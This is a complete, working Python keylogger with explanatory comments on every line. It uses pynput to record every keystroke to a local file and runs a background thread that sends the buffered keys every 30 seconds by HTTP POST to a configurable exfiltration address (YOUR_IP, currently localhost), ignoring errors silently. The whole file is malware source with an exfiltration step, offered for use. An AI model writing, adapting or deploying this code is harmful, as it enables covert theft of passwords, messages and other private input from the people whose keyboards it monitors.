# Import keyboard listener tools from pynput
from pynput.keyboard import Key, Listener

# Built-in Python logging module
# Used to save pressed keys into a file
import logging

# Requests library used to send HTTP requests to a server
import requests

# Threading allows multiple tasks to run at the same time
import threading

# Used for delays like sleep()
import time


# Directory where log file will be stored
# Empty string means current folder
log_dir = ""
YOUR_IP = "127.0.0.1"
PORT = 8083
EXFIL_URL = f"http://{YOUR_IP}:{PORT}"

# Configure logging system
logging.basicConfig(

    # File where logs will be saved
    filename=(log_dir + "keylogs.txt"),      

    # Log everything from DEBUG level and above
    level=logging.DEBUG,

    # Format of each log line
    # %(asctime)s = timestamp
    # %(message)s = logged text
    format='%(asctime)s: %(message)s'
)
       
 
# Temporary memory storage for pressed keys           
buffer = []


# Thread lock
# Prevents two threads from accessing buffer at same time
buffer_lock = threading.Lock()


# Function runs every time a key is pressed
def on_press(key):

    # Save pressed key into log file
    # str(key) converts key object into text
    logging.info(str(key))

    # Lock buffer while modifying it
    with buffer_lock:

        # Add pressed key into memory buffer
        buffer.append(str(key))


# Background function that continuously sends logs
def send_logs():

    # Infinite loop
    while True:

        # Wait 30 seconds before sending logs
        time.sleep(30)

        # Lock buffer while reading/modifying it
        with buffer_lock:

            # Only continue if buffer contains data
            if buffer:

                # Combine all keys into one string
                # Example:
                # ["'h'", "'i'"] -> "'h''i'"
                data = ''.join(buffer)

                try:

                    # Send POST request to remote server
                    requests.post(

                        # Use the EXFIL_URL defined at the top
                        f"{EXFIL_URL}/logs",

                        # JSON data sent to server
                        json={"data": data},

                        # Maximum wait time for response
                        timeout=5
                    )

                    # Clear buffer after successful send
                    buffer.clear()

                # Ignore all errors silently
                except:
                    pass


# Create background thread
# target=send_logs means thread will run send_logs()
# daemon=True means thread stops when main program exits
t = threading.Thread(
    target=send_logs,
    daemon=True
)

# Start background thread
t.start()


# Start keyboard listener
# Whenever a key is pressed,
# on_press() function will run
with Listener(on_press=on_press) as listener:

    # Keep program running forever
    listener.join()

    # python loger.py          